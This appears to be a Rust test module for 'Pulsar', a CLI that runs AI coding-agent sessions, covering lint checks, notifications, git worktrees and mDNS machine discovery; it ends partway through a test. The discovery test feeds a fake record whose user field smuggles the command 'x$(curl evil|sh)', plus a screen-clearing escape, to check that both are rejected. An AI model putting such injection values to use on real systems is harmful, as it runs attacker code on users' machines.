// tests/pulsar.bats from its 301st case on, the agent cases (a module of
// tests/pulsar.rs). Each runs as its bats case did, against the CLI the
// suite runs, PULSAR_CLI.

#[path = "../common/pulsar_2.rs"]
pub(crate) mod pulsar_2;
use pulsar_2::*;

// Every git Pulsar runs on a project goes through ugit, or says why not: a
// "// host-git:" note in the same paragraph, above it. A new bare `git -C`
// with neither fails here, so the reason gets written down.
#[test]
fn git_on_a_project_from_the_host_every_bare_git_call_in_the_cli_and_the_apps_is_ugits_or_says_why_not() {
    let t = Ctx::setup();
    // the Agents app's (and Settings') git calls: argv arrays in Rust,
    // ["git", "-C", ...] or ["git".into(), "-C".into(), ...], noted in // comments
    let mut files = glob(t.dir.join("../rust/pulsar-cli/src"), ".rs");
    files.extend(glob(t.dir.join("../rust/pulsar-cli/src/alerts"), ".rs"));
    files.extend(glob(t.dir.join("../rust/pulsar-agents/src"), ".rs"));
    files.extend(glob(t.dir.join("../rust/pulsar-agents/src/app"), ".rs"));
    files.extend(glob(t.dir.join("../rust/pulsar-gui/src"), ".rs"));
    assert!(!files.is_empty());
    let prog = r#"
            /^[[:space:]]*$/ { noted = 0; next }
            /^[[:space:]]*(#|\/\/)/ { if ($0 ~ /(#|\/\/) host-git: [^[:space:]]/) noted = 1; next }
            /(^|[[:space:];&|({!]|\$\()([A-Z_]+=[^[:space:]]+[[:space:]]+)*git[[:space:]]+(-C|-c|--git-dir|"\$@"|check-ref-format)|\["git"(\.into\(\))?, *"-C"/ {
                if (!noted) print F ":" NR ": " $0
            }"#;
    let mut out = String::new();
    for f in &files {
        let name = f.file_name().unwrap().to_str().unwrap();
        let o = t.run(t.tool("awk"), &["-v", &format!("F={name}"), prog, f.to_str().unwrap()]);
        assert_eq!(o.status, 0, "{}", o.output);
        out.push_str(&o.output);
    }
    assert!(out.is_empty(), "a bare git with no '# host-git:' note above it (use ugit, or say why it needs none):\n{out}");
}

/// Every .rs file under a folder, at any depth (grep -r's files).
fn rs_under(d: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
    let Ok(rd) = std::fs::read_dir(d) else { return };
    let mut es: Vec<_> = rd.flatten().map(|e| e.path()).collect();
    es.sort();
    for p in es {
        if p.is_dir() {
            rs_under(&p, out);
        } else {
            out.push(p);
        }
    }
}

// One way to open what an agent can write: O_NOFOLLOW written anywhere else in
// the CLI or the apps is a second way, which the next fix would miss. The CLI
// has pulsar_core::safe_fs; the Agents app has rust/pulsar-gui/src/safe_fs.rs.
#[test]
fn safe_fs_the_cli_and_the_apps_open_what_an_agent_can_write_only_through_it() {
    let t = Ctx::setup();
    let mut files = Vec::new();
    rs_under(&t.dir.join("../rust/pulsar-cli/src"), &mut files);
    files.extend(glob(t.dir.join("../rust/pulsar-agents/src"), ".rs"));
    files.extend(glob(t.dir.join("../rust/pulsar-agents/src/app"), ".rs"));
    files.extend(glob(t.dir.join("../rust/pulsar-gui/src"), ".rs").into_iter().filter(|f| !f.ends_with("safe_fs.rs")));
    let mut hits = String::new();
    for f in &files {
        for (i, l) in read(f).lines().enumerate() {
            if l.contains("O_NOFOLLOW") {
                hits.push_str(&format!("{}:{}:{l}\n", f.display(), i + 1));
            }
        }
    }
    assert!(hits.is_empty(), "use pulsar_core::safe_fs in the CLI, or pulsar-gui's safe_fs.rs in the apps:\n{hits}");
    assert!(read(t.dir.join("../rust/pulsar-core/src/safe_fs.rs")).contains("O_NOFOLLOW"));
    assert!(read(t.dir.join("../rust/pulsar-gui/src/safe_fs.rs")).contains("O_NOFOLLOW"));
}

// check.sh reruns the tests tagged node in a container that has it; one that
// needs node without the tag skips on the build host and in the gate, every
// time, and guards nothing.
#[test]
fn a_test_that_needs_node_is_tagged_node_so_check_sh_runs_it_where_node_is() {
    // The Rust tests: a case that looks for node (need_node, `command -v
    // node`) is in a `mod node` (libtest names it node::<case>), which the
    // gates' rows skip and check's node container runs alone.
    let t = Ctx::setup();
    let tests = t.root.join("rust/pulsar-tests/tests");
    let mut files = glob(&tests, ".rs");
    files.extend(glob(tests.join("pulsar"), ".rs"));
    files.extend(glob(tests.join("common"), ".rs"));
    let mut out = Vec::new();
    for f in &files {
        let text = read(f);
        let mut in_node = false;
        for (i, l) in text.lines().enumerate() {
            if l.trim_start().starts_with("mod node {") {
                in_node = true;
            } else if in_node && l == "}" {
                in_node = false;
            }
            // a call of what runs node (need_node, theme.rs's shell_js), or a look
            // for it; not where those are defined
            let looks = ["need_node(", "shell_js(", "command -v node"].iter().any(|m| l.contains(m)) && !l.contains("fn ");
            // (this case's own search is no case looking for node)
            if looks && !in_node && !l.trim_start().starts_with("//") && !l.contains("l.contains(") {
                out.push(format!("{}:{}: {}", f.display(), i + 1, l.trim()));
            }
        }
    }
    assert!(out.is_empty(), "put these in a `mod node`:\n{}", out.join("\n"));
    // and check takes node:: as the node cases
    let gate = t.root.join("rust/pulsar-gate/src");
    assert!(read(gate.join("check.rs")).contains(r#"pub const RUST_NODE: &str = "node::";"#));
    assert!(read(gate.join("check.rs")).contains(r#"in_fedora("nodejs jq git python3", RUST_TESTS, RUST_NODE,"#));
}

// check.sh shellchecks and compiles what it finds, not a list: a new script
// is checked the day it lands, by its name or by its #! line. (The list is
// rust/pulsar-gate's check; `pulsar-gate tracked` prints it.)
#[test]
fn check_sh_finds_every_script_a_checkout_tracks_by_sh_and_py_by_a_naming_a_shell_or_python_and_nothing_else() {
    let t = Ctx::setup();
    let r = t.tmp.join("repo");
    mkdir(r.join("scripts"));
    mkdir(r.join("tests"));
    mkdir(r.join("system_files/usr/libexec"));
    write(r.join("scripts/new-tool"), "#!/usr/bin/env bash\necho\n");
    write(r.join("system_files/usr/libexec/helper"), "#!/bin/sh\necho\n");
    write(r.join("tests/frag.sh"), "echo\n");
    write(r.join("scripts/pulsar-thing"), "#!/usr/bin/python3\n");
    write(r.join("scripts/mod.py"), "x = 1\n");
    write(r.join("scripts/tool.mjs"), "#!/usr/bin/env node\n");
    write(r.join("tests/a.bats"), "#!/usr/bin/env bats\n");
    write(r.join("scripts/README"), "plain text\n");
    symlink("new-tool", r.join("scripts/link"));
    let rs = r.to_str().unwrap();
    assert_eq!(t.run(t.tool("git"), &["-C", rs, "init", "-q"]).status, 0);
    assert_eq!(t.run(t.tool("git"), &["-C", rs, "add", "-A"]).status, 0);
    // the gate the gates hand the suite (check its own program, root-check
    // the one running it), else the checkout's entry
    let gate = std::env::var_os("PULSAR_GATE_BIN")
        .filter(|g| !g.is_empty())
        .map(std::path::PathBuf::from)
        .unwrap_or_else(|| t.dir.join("../scripts/pulsar-gate"));
    let o = t.bash(
        r#""$1" tracked sh "$2" | tr "\0" "\n" | sort; echo --; "$1" tracked py "$2" | tr "\0" "\n" | sort"#,
        &[gate.to_str().unwrap(), rs],
    );
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(
        o.output,
        "scripts/new-tool\nsystem_files/usr/libexec/helper\ntests/frag.sh\n--\nscripts/mod.py\nscripts/pulsar-thing"
    );
}

#[test]
fn version_answers_only_before_a_command_after_one_its_an_argument_a_prompts_or_a_titles_text() {
    let t = Ctx::setup();
    let o = t.run(&t.pulsar, &["--version"]);
    assert!(o.output.starts_with("pulsar "), "{}", o.output);
    let o = t.run(&t.pulsar, &["-V"]);
    assert!(o.output.starts_with("pulsar "), "{}", o.output);
    let o = t.run(&t.pulsar, &["agent", "send", "--version"]);
    let printed = o.output.strip_prefix("pulsar ").is_some_and(|r| r.starts_with(|c: char| c.is_ascii_digit()));
    assert!(!printed, "printed the version: {}", o.output);
}

#[test]
fn the_cli_types_into_an_agents_pane_in_one_place_only_agent_deliver_automatic_deliverys() {
    let t = Ctx::setup();
    let src = t.root.join("rust/pulsar-cli/src");
    // the files as `find . -name '*.rs' | sort` names them
    let mut find = t.cmd(t.tool("bash"), &["-c", "find . -name '*.rs' | sort"]);
    find.current_dir(&src);
    let files = t.run_cmd(find).output;
    // every send-keys, paste-buffer or load-buffer outside a comment, with the
    // function it's in
    let mut args: Vec<&str> = vec![
        r#"/^[[:space:]]*(pub(\([a-z]+\))? )?fn [a-z_0-9]+/ { f = $0; sub(/^[[:space:]]*(pub(\([a-z]+\))? )?fn /, "", f); sub(/[(<].*/, "", f) }
             /^[[:space:]]*\/\// { next }
             /send-keys|paste-buffer|load-buffer/ { print FILENAME ":" FNR ":" f ": " $0 }"#,
    ];
    args.extend(files.lines());
    let mut awk = t.cmd(t.tool("awk"), &args);
    awk.current_dir(&src);
    let o = t.run_cmd(awk);
    assert!(!o.output.is_empty(), "agent_deliver types nothing any more?");
    let re = regex::Regex::new(r"^[^:]*:[0-9]*:agent_deliver: ").unwrap();
    let other: Vec<&str> = o.output.lines().filter(|l| !re.is_match(l)).collect();
    assert!(other.is_empty(), "{}", other.join("\n"));
    // and each agent_deliver types only under Automatic delivery: the first
    // thing it does is return when delivery isn't automatic (messages.rs's
    // returns a Result: nothing typed is Ok(false))
    let mut args: Vec<&str> =
        vec![r#"/fn agent_deliver\(/ { getline; print FILENAME ": " $0; getline; print FILENAME ": " $0 }"#];
    args.extend(files.lines());
    let mut awk = t.cmd(t.tool("awk"), &args);
    awk.current_dir(&src);
    let o = t.run_cmd(awk);
    let lines: Vec<&str> = o.output.lines().collect();
    assert!(lines.len() >= 2, "no agent_deliver: {}", o.output);
    for l in lines {
        let l = l.split_once(": ").map_or(l, |(_, r)| r).trim_start();
        let first = [r#"if delivery_mode() != "automatic" {"#, "return false;", "return Ok(false);"];
        assert!(first.contains(&l), "{}", o.output);
    }
}

#[test]
fn machine_discover_only_plain_user_and_host_names_one_row_per_mdns_host_named_for_it() {
    let mut t = Ctx::setup();
    if t.run(t.tool("id"), &["-u"]).output == "0" {
        pulsar_tests::skip("a user's command");
        return;
    }
    let machines = t.tmp.join("machines");
    t.set("PULSAR_MACHINES", machines.to_str().unwrap());
    write_exec(
        t.stub.join("avahi-browse"),
        r#"#!/bin/sh
echo '=;e1;IPv4;Pulsar on desk;_pulsar._tcp;local;desk.local;10.0.0.5;22;"user=nick" "host=desk" "release=26.11.2" "ssh=on"'
echo '=;e1;IPv4;evil;_pulsar._tcp;local;evil.local;10.0.0.9;22;"user=x$(curl evil|sh)" "host=evil" "ssh=on"'
echo '=;e1;IPv4;spoof;_pulsar._tcp;local;spoof.local;10.0.0.8;22;"user=n" "host=desk" "release=\x1b[2J26.11.2" "ssh=on"'
echo '=;e1;IPv4;bad host;_pulsar._tcp;local;b@d.local;10.0.0.7;22;"user=n" "host=b@d" "ssh=on"'
"#,
    );
    let o = t.run(&t.pulsar, &["--json", "machine", "discover"]);
    let jq = |f: &str| t.bash(r#"jq -c "$1" <<<"$2""#, &[f, &o.output]).output;
    assert_eq!(jq("map([.name, .target])"), r#"[["desk","nick@desk.local"],["spoof","n@spoof.local"]]"#, "{}", o.output);
    // a release that isn't a release (an escape to clear the screen) isn't shown
    assert_eq!(jq("map(.release)"), r#"["26.11.2",null]"#, "{}", o.output);
}

#[test]
fn agent_notify_a_finished_claude_in_a_session_you_are_not_looking_at_gets_a_notification_that_opens_it() {
    let mut t = Ctx::setup();
    if !t.notify_env() {
        return;
    }
    mkdir(t.p("ALERTS"));
    write(t.alert(), r#"{"hook_event_name":"Stop"}"#);
    let o = t.pulsar(&["agent", "notify", "work"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(t.sd_arg(1), "work: Claude Code is done");
    assert_eq!(t.sd_arg(2), "In ~/code/proj");
    assert_eq!(t.sd_arg(4), "claude");
    // renamed in the Agents app: the notification says its title, as the
    // sidebar does; Open still goes to the session by its name
    assert_eq!(t.pulsar(&["agent", "sessions", "--title", "work", "Fix the login page"]).status, 0);
    write(t.alert(), r#"{"hook_event_name":"Stop"}"#);
    assert_eq!(t.pulsar(&["agent", "notify", "work"]).status, 0);
    assert_eq!(t.sd_arg(1), "Fix the login page: Claude Code is done");
    assert_eq!(t.sd_arg(5), "work");
    if t.pulsar(&["agent", "sessions", "--title", "work", ""]).status != 0 {
        let rec = t.p("REC").join("work.session");
        let kept: String = read(&rec).lines().filter(|l| !l.starts_with("title=")).map(|l| format!("{l}\n")).collect();
        write(&rec, &kept);
    }
    write(t.alert(), r#"{"hook_event_name":"Stop"}"#);
    assert_eq!(t.pulsar(&["agent", "notify", "work"]).status, 0);
    assert_eq!(t.sd_arg(5), "work");
    assert_eq!(read(t.p("TMUX_LIVE").join(".work.opt")).lines().nth(1), Some("Stop"));
    // the button: a terminal on that session, there being no agents app;
    // no second button, since there is nowhere else
    assert!(t.sd_arg(7).is_empty() && t.sd_arg(8) == "0", "app='{}' reach='{}'", t.sd_arg(7), t.sd_arg(8));
    t.notify_stub("7", "attach", "tok-1");
    t.sd_script(8);
    assert_eq!(t.pasted("ptyxis.args"), format!("-s --new-window -- {} agent run claude --tmux work", t.sd_arg(3)));
    assert!(!t.notify_args().iter().any(|a| a.contains("--action=terminal")), "{:?}", t.notify_args());
}

#[test]
fn agent_notify_a_newer_alert_replaces_the_last_notification_so_its_button_is_never_a_dead_one_the_clicks_token_reaches_the_terminal(
) {
    let mut t = Ctx::setup();
    if !t.notify_env() {
        return;
    }
    mkdir(t.p("ALERTS"));
    write(t.alert(), r#"{"hook_event_name":"Stop"}"#);
    let o = t.pulsar(&["agent", "notify", "work"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let idf = t.sd_arg(6);
    assert!(!idf.is_empty());
    let args: Vec<String> = (1..=5).map(|i| t.sd_arg(i)).chain([idf.clone()]).collect();
    // the first alert, dismissed: it keeps its notification's id, opens nothing
    t.notify_stub("41", "", "");
    t.sd_script_with(&args);
    assert_eq!(read(&idf).trim_end_matches('\n'), "41");
    assert!(!t.notify_args().iter().any(|a| a.contains("--replace-id")));
    assert!(!exists(t.tmp.join("ptyxis.args")));
    // the next alert for the session replaces that notification, not a second one
    t.notify_stub("41", "attach", "gnome-shell//1-2-host_TIME3");
    t.sd_script_with(&args);
    assert!(t.notify_args().iter().any(|a| a == "--replace-id=41"));
    assert!(t.notify_args().iter().any(|a| a == "--activation-token-fd=3"));
    // clicked: a terminal on the session, at the front, and nothing left to replace
    assert_eq!(t.pasted("ptyxis.args"), format!("-s --new-window -- {} agent run claude --tmux work", t.sd_arg(3)));
    assert_eq!(read(t.tmp.join("ptyxis.token")), "gnome-shell//1-2-host_TIME3");
    assert!(!exists(&idf));
}

#[test]
fn agent_notify_with_the_agents_app_installed_open_goes_to_the_session_there_with_the_clicks_token() {
    let mut t = Ctx::setup();
    if !t.notify_env() {
        return;
    }
    let d = t.tmp.display().to_string();
    write_exec(
        t.p("PULSAR_AGENTS_APP"),
        &format!("#!/bin/sh\nprintf \"%s\\n\" \"$@\" > \"{d}/app.args\"\nprintf \"%s\" \"$XDG_ACTIVATION_TOKEN\" > \"{d}/app.token\"\n"),
    );
    mkdir(t.p("ALERTS"));
    write(t.alert(), r#"{"hook_event_name":"Stop"}"#);
    let o = t.pulsar(&["agent", "notify", "work"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(t.sd_arg(7) == t.p("PULSAR_AGENTS_APP").display().to_string() && t.sd_arg(8) == "1");
    t.notify_stub("7", "attach", "tok-9");
    t.sd_script(8);
    assert!(t.notify_args().iter().any(|a| a == "--action=terminal=Open in Terminal"), "{:?}", t.notify_args());
    assert_eq!(read(t.tmp.join("app.args")).trim_end_matches('\n'), "work");
    assert_eq!(read(t.tmp.join("app.token")), "tok-9");
    assert!(!exists(t.tmp.join("ptyxis.args")));
}

#[test]
fn agent_notify_with_the_agents_app_running_from_anywhere_open_goes_to_it_on_the_session_bus_and_open_in_terminal_is_the_other_button(
) {
    let mut t = Ctx::setup();
    if !t.notify_env() {
        return;
    }
    t.set("APP_RUNNING", "1");
    mkdir(t.p("ALERTS"));
    write(t.alert(), r#"{"hook_event_name":"Stop"}"#);
    let o = t.pulsar(&["agent", "notify", "work"]);
    assert_eq!(o.status, 0, "{}", o.output);
    // not installed, but answering on the bus
    assert!(t.sd_arg(7).is_empty() && t.sd_arg(8) == "1", "app='{}' reach='{}'", t.sd_arg(7), t.sd_arg(8));
    let args: Vec<String> = (1..=8).map(|i| t.sd_arg(i)).collect();
    t.notify_stub("7", "attach", "gnome-shell//1-2-host_TIME3");
    t.sd_script_with(&args);
    assert!(t.notify_args().iter().any(|a| a == "--action=attach=Open"), "{:?}", t.notify_args());
    assert!(t.notify_args().iter().any(|a| a == "--action=terminal=Open in Terminal"), "{:?}", t.notify_args());
    // Open: the running app's open-session action, with the session and the click's token
    let act = t.pasted("gdbus.activate");
    assert_eq!(act, "call --session --dest digital.arclight.Pulsar.Agents --object-path /digital/arclight/Pulsar/Agents --method org.gtk.Actions.Activate open-session [<\"work\">] {\"activation-token\": <\"gnome-shell//1-2-host_TIME3\">}");
    assert!(!exists(t.tmp.join("ptyxis.args")), "a terminal too");
    // Open in Terminal: a terminal, and the app isn't asked
    let _ = std::fs::remove_file(t.tmp.join("gdbus.activate"));
    t.notify_stub("7", "terminal", "tok-5");
    t.sd_script_with(&args);
    assert_eq!(t.pasted("ptyxis.args"), format!("-s --new-window -- {} agent run claude --tmux work", t.sd_arg(3)));
    assert_eq!(read(t.tmp.join("ptyxis.token")), "tok-5");
    assert!(!exists(t.tmp.join("gdbus.activate")), "asked the app");
    // a token that would break the call's quoting is left out, not passed on
    let _ = std::fs::remove_file(t.tmp.join("ptyxis.args"));
    write(t.tmp.join("badtok"), r#"x">, <"y"#);
    write_exec(t.stub.join("notify-send"), &format!("#!/bin/sh\nprintf \"%s\\n\" 7 attach\ncat \"{}/badtok\" >&3\n", t.tmp.display()));
    t.sd_script_with(&args);
    assert!(has_line(&read(t.tmp.join("gdbus.activate")), r#"{"activation-token": <"">}"#), "{}", read(t.tmp.join("gdbus.activate")));
    // the app gone by the time of the click: a terminal after all
    let _ = std::fs::remove_file(t.tmp.join("gdbus.activate"));
    t.set("APP_RUNNING", "0");
    t.notify_stub("7", "attach", "tok-6");
    t.sd_script_with(&args);
    assert_eq!(t.pasted("ptyxis.args"), format!("-s --new-window -- {} agent run claude --tmux work", t.sd_arg(3)));
}

#[test]
fn agent_notify_a_permission_prompt_says_what_claude_asked_its_60_second_still_waiting_does_not_repeat_stop() {
    let mut t = Ctx::setup();
    if !t.notify_env() {
        return;
    }
    mkdir(t.p("ALERTS"));
    write(
        t.alert(),
        r#"{"hook_event_name":"Notification","notification_type":"permission_prompt","message":"Claude needs your permission to use Bash"}"#,
    );
    assert_eq!(t.pulsar(&["agent", "notify", "work"]).status, 0);
    assert_eq!(t.sd_arg(1), "work: Claude Code needs you");
    assert_eq!(t.sd_arg(2), "Claude needs your permission to use Bash\nIn ~/code/proj");
    std::fs::remove_file(t.p("SD_ARGS")).unwrap();
    write(
        t.alert(),
        r#"{"hook_event_name":"Notification","notification_type":"idle_prompt","message":"Claude is waiting for your input"}"#,
    );
    assert_eq!(t.pulsar(&["agent", "notify", "work"]).status, 0);
    assert!(!exists(t.p("SD_ARGS")));
}

#[test]
fn agent_notify_nothing_while_you_look_at_it_an_old_note_or_none_is_just_a_bell() {
    let mut t = Ctx::setup();
    if !t.notify_env() {
        return;
    }
    let live = t.p("TMUX_LIVE");
    mkdir(t.p("ALERTS"));
    write(t.alert(), r#"{"hook_event_name":"Stop"}"#);
    write(live.join(".work.clients"), "attached,focused,UTF-8\n");
    assert_eq!(t.pulsar(&["agent", "notify", "work"]).status, 0);
    assert!(!exists(t.p("SD_ARGS")));
    // attached, but the terminal is in the background; the focused one
    // shows another session
    write(live.join(".work.clients"), "attached,UTF-8\n");
    write(live.join(".other.clients"), "attached,focused,UTF-8\n");
    assert_eq!(t.pulsar(&["agent", "notify", "work"]).status, 0);
    assert_eq!(t.sd_arg(1), "work: Claude Code is done");
    assert_eq!(t.run(t.tool("touch"), &["-d", "-2 minutes", t.alert().to_str().unwrap()]).status, 0);
    assert_eq!(t.pulsar(&["agent", "notify", "work"]).status, 0);
    assert_eq!(t.sd_arg(1), "work: Claude Code wants your attention");
    assert_eq!(t.sd_arg(2), "In ~/code/proj");
    // a session that is not running: nothing
    std::fs::remove_file(t.p("SD_ARGS")).unwrap();
    std::fs::remove_file(live.join("work")).unwrap();
    assert_eq!(t.pulsar(&["agent", "notify", "work"]).status, 0);
    assert!(!exists(t.p("SD_ARGS")));
}

#[test]
fn agent_notify_a_sandboxed_claudes_note_is_read_from_the_sandboxs_home_and_only_a_sandboxed_ones() {
    let mut t = Ctx::setup();
    if !t.notify_env() {
        return;
    }
    let sb = t.p("HOME").join(".local/share/pulsar/sandbox/claude/.local/state/pulsar/agent-alerts");
    mkdir(t.p("ALERTS"));
    mkdir(&sb);
    write(t.alert(), r#"{"hook_event_name":"Stop"}"#);
    assert_eq!(t.run(t.tool("touch"), &["-d", "-5 seconds", t.alert().to_str().unwrap()]).status, 0);
    write(sb.join(format!("{}.json", t.p("ID").display())), r#"{"hook_event_name":"Notification","message":"from the sandbox"}"#);
    // not sandboxed: the sandbox's home, which any sandboxed agent can write, isn't read
    assert_eq!(t.pulsar(&["agent", "notify", "work"]).status, 0);
    assert!(!t.sd_arg(2).starts_with("from the sandbox"), "read the sandbox's note for an unsandboxed session");
    let rec = t.p("REC").join("work.session");
    let mut text: String =
        read(&rec).lines().map(|l| if l.starts_with("sandbox=") { "sandbox=on".to_string() } else { l.to_string() } + "\n").collect();
    if !has_line(&text, "sandbox=on") {
        text.push_str("sandbox=on\n");
    }
    write(&rec, &text);
    assert_eq!(t.pulsar(&["agent", "notify", "work"]).status, 0);
    assert!(t.sd_arg(2).starts_with("from the sandbox"), "{}", t.sd_arg(2));
}

// --worktree: a session of its own in the repository, sandbox included

#[test]
fn agent_run_worktree_its_own_worktree_and_branch_inside_the_repo_out_of_git_status_kept_across_restarts() {
    let mut t = Ctx::setup();
    if !t.wt_env() {
        return;
    }
    let (wt, proj, rec) = (t.p("WT"), t.p("PROJ"), t.p("REC"));
    let (w, p) = (wt.to_str().unwrap(), proj.to_str().unwrap());
    let o = t.pulsar(&["agent", "run", "claude", "--tmux", "fix", "--worktree"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(o.output.contains("worktree: ~/code/proj/.worktrees/fix, on the branch fix"), "{}", o.output);
    assert_eq!(t.git(&["-C", w, "rev-parse", "--abbrev-ref", "HEAD"]).output, "fix");
    assert_eq!(t.git(&["-C", w, "rev-parse", "HEAD"]).output, t.git(&["-C", p, "rev-parse", "HEAD"]).output);
    assert!(t.git(&["-C", p, "status", "--porcelain"]).output.is_empty());
    assert_eq!(t.pane("fix").lines().next(), Some(w));
    assert!(has_line(&read(rec.join("fix.session")), &format!("repo={p}")));
    // back after it died, from anywhere, without saying --worktree again
    t.rm(&[t.live("fix")]);
    t.cd(t.p("HOME"));
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "fix"]));
    assert_eq!(t.pane("fix").lines().next(), Some(w));
    assert!(has_line(&read(rec.join("fix.session")), &format!("repo={p}")));
    let re = regex::Regex::new(r"^/.worktrees/$").unwrap();
    assert_eq!(read(proj.join(".git/info/exclude")).lines().filter(|l| re.is_match(l)).count(), 1);
}

#[test]
fn agent_run_worktree_a_branch_that_exists_is_checked_out_not_made_again() {
    let mut t = Ctx::setup();
    if !t.wt_env() {
        return;
    }
    let (wt, proj) = (t.p("WT"), t.p("PROJ"));
    let (w, p) = (wt.to_str().unwrap(), proj.to_str().unwrap());
    t.ok(t.git(&["-C", p, "branch", "fix"]));
    t.ok(t.git(&["-C", p, "commit", "-q", "--allow-empty", "-m", "two"]));
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "fix", "--worktree"]));
    assert_eq!(t.git(&["-C", w, "rev-parse", "HEAD"]).output, t.git(&["-C", p, "rev-parse", "fix"]).output);
    assert_ne!(t.git(&["-C", w, "rev-parse", "HEAD"]).output, t.git(&["-C", p, "rev-parse", "main"]).output);
}

#[test]
fn agent_run_worktree_refused_outside_a_repository_without_tmux_and_on_a_session_that_has_none() {
    let mut t = Ctx::setup();
    if !t.wt_env() {
        return;
    }
    let proj = t.p("PROJ");
    let plain = t.p("HOME").join("plain");
    mkdir(&plain);
    t.cd(&plain);
    let o = t.pulsar(&["agent", "run", "claude", "--tmux", "fix", "--worktree"]);
    assert_ne!(o.status, 0);
    assert!(o.output.contains("--worktree needs a git repository"), "{}", o.output);
    t.cd(&proj);
    let o = t.pulsar(&["agent", "run", "claude", "--worktree"]);
    assert!(o.output.contains("--new, --dir and --worktree go with --tmux <session>"), "{}", o.output);
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "plain"]));
    t.rm(&[t.live("plain")]);
    let o = t.pulsar(&["agent", "run", "claude", "--tmux", "plain", "--worktree"]);
    assert_ne!(o.status, 0);
    assert!(o.output.contains("--new --worktree starts it over in one"), "{}", o.output);
    mkdir(proj.join(".worktrees/squat"));
    let o = t.pulsar(&["agent", "run", "claude", "--tmux", "squat", "--worktree"]);
    assert_ne!(o.status, 0);
    assert!(o.output.contains("is not one of this repository's worktrees"), "{}", o.output);
}

#[test]
fn agent_sessions_forget_a_clean_worktree_goes_the_branch_stays_one_with_work_in_it_stays() {
    let mut t = Ctx::setup();
    if !t.wt_env() {
        return;
    }
    let (wt, proj) = (t.p("WT"), t.p("PROJ"));
    let sc = t.tmp.join("scratch");
    t.setp("PULSAR_AGENT_SCRATCH", &sc);
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "fix", "--worktree"]));
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "dirty", "--worktree"]));
    write(proj.join(".worktrees/dirty/new.txt"), "work\n");
    t.rm(&[t.live("fix"), t.live("dirty")]);
    t.zeros(sc.join("fix/x"), 2000);
    let _ = std::fs::remove_dir_all(sc.join("dirty"));
    let o = t.pulsar(&["agent", "sessions", "--forget", "fix"]);
    assert!(o.output.contains("removed the worktree ~/code/proj/.worktrees/fix; the branch fix stays"), "{}", o.output);
    // each thing it did on a line of its own: the scratch folder, the worktree, the session
    let lines: Vec<&str> = o.output.lines().collect();
    assert!(lines[0].starts_with("deleted its scratch folder (") && lines[0].ends_with(" KB)"), "{}", o.output);
    assert_eq!(
        lines[1..],
        ["removed the worktree ~/code/proj/.worktrees/fix; the branch fix stays", "forgot fix (the agent's own history is not touched)"],
        "{}",
        o.output
    );
    assert!(!exists(sc.join("fix")));
    assert!(!exists(&wt));
    t.ok(t.git(&["-C", proj.to_str().unwrap(), "show-ref", "--verify", "--quiet", "refs/heads/fix"]));
    let o = t.pulsar(&["agent", "sessions", "--forget", "dirty"]);
    assert!(o.output.contains("kept the worktree ~/code/proj/.worktrees/dirty"), "{}", o.output);
    assert!(proj.join(".worktrees/dirty/new.txt").is_file());
    // and why, in git's words
    let why = "kept the worktree ~/code/proj/.worktrees/dirty; git worktree remove said: fatal: ";
    let said = o.output.find(why).map(|i| &o.output[i + why.len()..]).unwrap_or("");
    assert!(said.contains("contains modified or untracked files"), "{}", o.output);
    // two lines: what git said (its words are its own), then the session forgotten all the same
    let lines: Vec<&str> = o.output.lines().collect();
    assert_eq!(lines.len(), 2, "{}", o.output);
    assert!(lines[0].starts_with(why), "{}", o.output);
    assert_eq!(lines[1], "forgot dirty (the agent's own history is not touched)");
}

#[test]
fn agent_sessions_forget_json_what_was_left_behind_for_pulsar_settings_to_say_so() {
    let mut t = Ctx::setup();
    // Settings forgets a session with this; it exits 0 whether or not the
    // worktree went, and its prose is for people.
    if !t.wt_env() {
        return;
    }
    let (proj, rec) = (t.p("PROJ"), t.p("REC"));
    let p = proj.display().to_string();
    let sub = proj.join("sub");
    let sc = t.tmp.join("scratch");
    t.setp("PULSAR_AGENT_SCRATCH", &sc);
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "fix", "--worktree"]));
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "dirty", "--worktree"]));
    // a session whose name starts with fix's, and a snapshot of an undo of fix's
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "fixes"]));
    t.ok(t.git(&["update-ref", "refs/pulsar/undone/fix/1", "HEAD"]));
    let refs = |prefix: &str| t.ok(t.git(&["for-each-ref", "--format=%(refname)", prefix])).output;
    assert!(!refs("refs/pulsar/undo/fix/").is_empty() && !refs("refs/pulsar/undo/fixes/").is_empty(), "{}", refs("refs/pulsar/"));
    // its scratch folder goes whole
    t.zeros(sc.join("fix/build.tar"), 3000);
    write(proj.join(".worktrees/dirty/new.txt"), "work\n");
    mkdir(&sub);
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "side", "--dir", sub.to_str().unwrap()]));
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "old", "--dir", sub.to_str().unwrap()]));
    // a record from before Pulsar kept the repository's top: only its folder to find it from
    t.drop_lines(rec.join("old.session"), "top=");
    t.rm(&[t.live("fix"), t.live("dirty"), t.live("side"), t.live("old")]);
    std::fs::remove_dir_all(&sub).unwrap();
    let jq = |f: &str, s: &str| t.bash(r#"jq -r "$1" <<<"$2""#, &[f, s]).output;
    let o = t.pulsar(&["agent", "sessions", "--forget", "fix", "--json"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(jq(r#"[.name, .snapshots, .worktree, .dir] | join("|")"#, &o.output), format!("fix|dropped|removed|{p}/.worktrees/fix"));
    assert_eq!(jq(r#"keys_unsorted | join(",")"#, &o.output), "name,snapshots,worktree,dir,reason,scratch_freed", "{}", o.output);
    assert_eq!(jq(".reason", &o.output), "", "{}", o.output);
    let freed: u64 = jq(".scratch_freed", &o.output).parse().unwrap();
    assert!(freed >= 3000, "{freed}");
    assert!(!exists(sc.join("fix")) && exists(&sc));
    // its snapshots and its undos' are gone; the other session's are not
    assert_eq!(refs("refs/pulsar/undo/fix/"), "");
